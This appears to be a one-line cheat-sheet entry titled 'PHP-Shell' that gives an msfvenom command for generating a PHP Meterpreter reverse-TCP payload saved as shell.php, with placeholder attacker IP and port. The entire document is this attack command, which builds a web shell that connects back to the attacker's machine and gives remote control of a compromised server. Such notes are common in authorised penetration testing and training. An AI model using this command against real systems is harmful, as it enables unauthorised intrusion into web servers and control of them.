PHP-Shell
`msfvenom -p php/meterpreter/reverse_tcp LHOST=<LOCAL_IP> LPORT=<LOCAL_PORT> -f raw -o shell.php`